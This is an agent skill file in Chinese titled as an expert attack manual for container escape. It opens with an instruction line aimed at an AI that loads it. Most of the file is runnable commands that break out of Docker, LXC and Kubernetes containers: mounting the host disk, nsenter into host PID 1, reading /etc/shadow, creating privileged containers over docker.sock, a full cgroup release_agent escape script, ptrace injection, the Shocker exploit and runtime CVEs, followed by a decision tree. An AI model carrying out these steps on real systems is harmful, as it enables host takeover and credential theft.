---
name: container-escape-techniques
description: >-
  容器逃逸手册。当在 Docker 容器、LXC 或 Kubernetes pod 内操作，需要通过特权模式、capabilities、Docker socket、cgroup 滥用、命名空间技巧或运行时漏洞逃逸到宿主机时使用。
---

# SKILL: 容器逃逸技术 — 专家攻击手册

> **AI LOAD INSTRUCTION**: 专家级容器逃逸技术。涵盖特权容器突破、capability 滥用、Docker socket 利用、cgroup release_agent、命名空间逃逸、运行时 CVE 以及 Kubernetes pod 逃逸。基础模型会忽略通过组合 capability 和 cgroup 操纵实现的隐蔽逃逸路径。

## 0. 相关路由

深入之前，考虑加载：

- [linux-privilege-escalation](../linux-privilege-escalation/SKILL.md) 当你需要先在容器内获取 root 权限再尝试逃逸时
- [kubernetes-pentesting](../kubernetes-pentesting/SKILL.md) 用于 pod 逃逸之外的 K8s 特有攻击路径
- [linux-security-bypass](../linux-security-bypass/SKILL.md) 当 seccomp/AppArmor 阻止你的逃逸技术时

### 进阶参考

当你需要以下内容时，也加载 [DOCKER_ESCAPE_CHAINS.md](./DOCKER_ESCAPE_CHAINS.md)：
- 针对常见配置错误的分步逃逸链
- Docker-in-Docker 逃逸场景
- 包含完整命令序列的 Kubernetes 特有逃逸路径

---

## 1. 我是否在容器中？

```bash
# Quick checks
cat /proc/1/cgroup 2>/dev/null | grep -qi "docker\|kubepods\|containerd"
ls -la /.dockerenv 2>/dev/null
cat /proc/self/mountinfo | grep -i "overlay\|docker\|kubelet"
hostname    # random hex = likely container

# Detailed check
cat /proc/1/status | head -5   # PID 1 is not systemd/init?
mount | grep -i "overlay"      # overlay filesystem?
ip addr                         # veth interface? limited NICs?
```

### 容器检测工具

```bash
# amicontained: shows container runtime, capabilities, seccomp
./amicontained

# deepce: Docker enumeration and exploit suggester
./deepce.sh

# CDK: all-in-one container pentesting toolkit
./cdk evaluate
```

---

## 2. 特权容器逃逸

如果使用了 `--privileged` 标志，容器拥有几乎全部宿主机 capability 和设备访问权限。

### 2.1 挂载宿主机文件系统

```bash
# Check if privileged
cat /proc/self/status | grep CapEff
# CapEff: 0000003fffffffff = fully privileged

# Find host disk
fdisk -l 2>/dev/null || lsblk
# Usually /dev/sda1 or /dev/vda1

# Mount host root
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host

# Access host filesystem
cat /mnt/host/etc/shadow
chroot /mnt/host bash
```

### 2.2 nsenter（进入宿主机命名空间）

```bash
# From privileged container, enter host PID 1's namespaces
nsenter --target 1 --mount --uts --ipc --net --pid -- bash

# This gives a shell in the host's namespace context
# Effectively a full host shell
```

### 2.3 特权 + 宿主机 PID 命名空间

```bash
# If hostPID: true is set (Kubernetes)
# Access host processes via /proc
ls /proc/1/root/     # Host root filesystem
cat /proc/1/root/etc/shadow

# Inject into host process
nsenter --target 1 --mount -- bash
```

---

## 3. 基于 CAPABILITY 的逃逸

### 3.1 CAP_SYS_ADMIN — 最通用

```bash
# Check capabilities
capsh --print 2>/dev/null
grep CapEff /proc/self/status

# Escape via mounting
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
# Or mount host filesystem if device access exists
mount /dev/sda1 /mnt/host 2>/dev/null
```

### 3.2 CAP_SYS_PTRACE — 进程注入

```bash
# Inject shellcode into a host process (requires host PID namespace)
# Find a root process
ps aux | grep root

# Use gdb or python-ptrace to inject
python3 << 'EOF'
import ctypes
import ctypes.util

libc = ctypes.CDLL(ctypes.util.find_library("c"))

# Attach to host process, inject shellcode
# ... (full inject_shellcode implementation)
EOF
```

### 3.3 CAP_NET_ADMIN

```bash
# Manipulate host network if host network namespace is shared
# ARP spoofing, route manipulation, traffic interception
iptables -L            # Can see/modify host firewall rules?
ip route               # Can modify routing?
```

### 3.4 CAP_DAC_READ_SEARCH（Shocker Exploit）

```bash
# open_by_handle_at() bypass — read files from host
# Compile and run the "shocker" exploit
# Works when DAC_READ_SEARCH capability is granted
gcc shocker.c -o shocker
./shocker /etc/shadow   # Read host file
```

---

## 4. DOCKER SOCKET 逃逸（/var/run/docker.sock）

```bash
ls -la /var/run/docker.sock   # Check if mounted

# With Docker CLI:
docker run -v /:/host --privileged -it alpine chroot /host bash

# Without CLI (curl only) — create privileged container via API:
curl -s --unix-socket /var/run/docker.sock \
  -X POST http://localhost/containers/create \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Tty":true,"OpenStdin":true,
       "HostConfig":{"Binds":["/:/host"],"Privileged":true}}'
# Start → Exec chroot /host bash (see DOCKER_ESCAPE_CHAINS.md for full sequence)
```

---

## 5. CGROUP V1 RELEASE_AGENT 逃逸

拥有 CAP_SYS_ADMIN + cgroup v1 的容器的经典逃逸方式。

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p $d/w && echo 1 > $d/w/notify_on_release
host_path=$(sed -n 's/.*\bperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > $d/release_agent

cat > /cmd << 'EOF'
#!/bin/sh
cat /etc/shadow > /output 2>&1       # Or: reverse shell
EOF
chmod +x /cmd

sh -c "echo \$\$ > $d/w/cgroup.procs" && sleep 1
cat /output
```

---

## 6. CGROUP V2 / eBPF 逃逸

```bash
# Cgroup v2: no release_agent file
# Check cgroup version:
mount | grep cgroup
# cgroup2 → v2

# eBPF-based escape (requires CAP_SYS_ADMIN + CAP_BPF or equivalent)
# Kernel ≥ 5.8 with unprivileged eBPF enabled
cat /proc/sys/kernel/unprivileged_bpf_disabled
# 0 = eBPF available to unprivileged users
```

---

## 7. 命名空间逃逸

### 用户命名空间

```bash
# If user namespace creation is allowed inside container:
unshare -U --map-root-user bash
# Now "root" inside new namespace
# Combined with other capabilities → mount host filesystem
```

### PID 命名空间逃逸

```bash
# If hostPID: true (shared PID namespace with host)
# Access host processes directly:
ls /proc/1/root/          # Host's root filesystem
cat /proc/1/root/etc/shadow

# Inject into host process:
nsenter -t 1 -m -u -i -n -p -- bash
```

---

## 8. 运行时漏洞

### runc CVE-2019-5736

在使用 `docker exec` 时覆盖宿主机 runc 二进制文件。

```bash
# Conditions: docker exec into a malicious container triggers exploit
# The container's /bin/sh is replaced with exploit binary
# When next exec happens → overwrites /usr/bin/runc on host

# PoC: modify entrypoint to overwrite runc
# This is a one-shot exploit — runc is replaced permanently
```

### containerd CVE-2020-15257

```bash
# Host network namespace shared + containerd < 1.3.9 / 1.4.3
# Abstract Unix socket accessible from container
# Connect to containerd shim API via @/containerd-shim/*.sock
```

### cgroups CVE-2022-0492

```bash
# Unpatched kernel allows cgroup escape without CAP_SYS_ADMIN
# release_agent writable by unprivileged user in container
```

---

## 9. KUBERNETES POD 逃逸

| 危险 Pod Spec | 逃逸方式 |
|---|---|
| `hostPID: true` | `nsenter -t 1 -m -u -i -n -p -- bash` |
| `hostNetwork: true` | 直接访问节点服务（Kubelet、etcd 等） |
| `hostPath: {path: /}` | `chroot /host bash` |
| `privileged: true` | 挂载宿主机磁盘 / nsenter |
| 具备 RBAC 的 SA token | 通过 API 创建新的特权 pod |

完整 K8s 攻击路径见 [kubernetes-pentesting](../kubernetes-pentesting/SKILL.md)。

---

## 10. 工具

| 工具 | 用途 | URL/命令 |
|---|---|---|
| **deepce** | Docker 枚举 + 利用建议 | `./deepce.sh` |
| **CDK** | 容器/K8s 利用工具包 | `./cdk evaluate` |
| **amicontained** | 显示容器运行时、caps、seccomp | `./amicontained` |
| **PEIRATES** | Kubernetes 渗透测试 | `./peirates` |
| **BOtB** | Break out the Box — 自动逃逸 | `./botb -autopwn` |

---

## 11. 容器逃逸决策树

```
Inside a container?
│
├── Privileged mode? (CapEff = 0000003fffffffff)
│   ├── Yes → mount host disk (§2.1) or nsenter (§2.2)
│   └── Partial capabilities? Check each:
│       ├── CAP_SYS_ADMIN → cgroup release_agent (§5) or mount (§3.1)
│       ├── CAP_SYS_PTRACE + hostPID → process injection (§3.2)
│       ├── CAP_DAC_READ_SEARCH → shocker exploit (§3.4)
│       └── CAP_NET_ADMIN + hostNetwork → network manipulation (§3.3)
│
├── Docker socket mounted? (/var/run/docker.sock)
│   └── Yes → create privileged container (§4)
│
├── Host PID namespace shared?
│   └── Yes → nsenter -t 1 or /proc/1/root access (§7)
│
├── Cgroup v1?
│   └── + CAP_SYS_ADMIN → release_agent escape (§5)
│
├── Runtime vulnerable?
│   ├── runc < 1.0.0-rc6 → CVE-2019-5736 (§8)
│   └── containerd < 1.3.9 → CVE-2020-15257 (§8)
│
├── Kernel vulnerable?
│   └── Check KERNEL_EXPLOITS_CHECKLIST in linux-privilege-escalation
│
├── Kubernetes pod?
│   ├── Service account with elevated RBAC? → create escape pod (§9)
│   └── hostPath volume? → access host filesystem
│
└── None of the above?
    ├── Run deepce/CDK for automated detection
    ├── Check for writable host mount points
    ├── Enumerate network for other containers/services
    └── Check /proc/self/mountinfo for interesting mounts
```
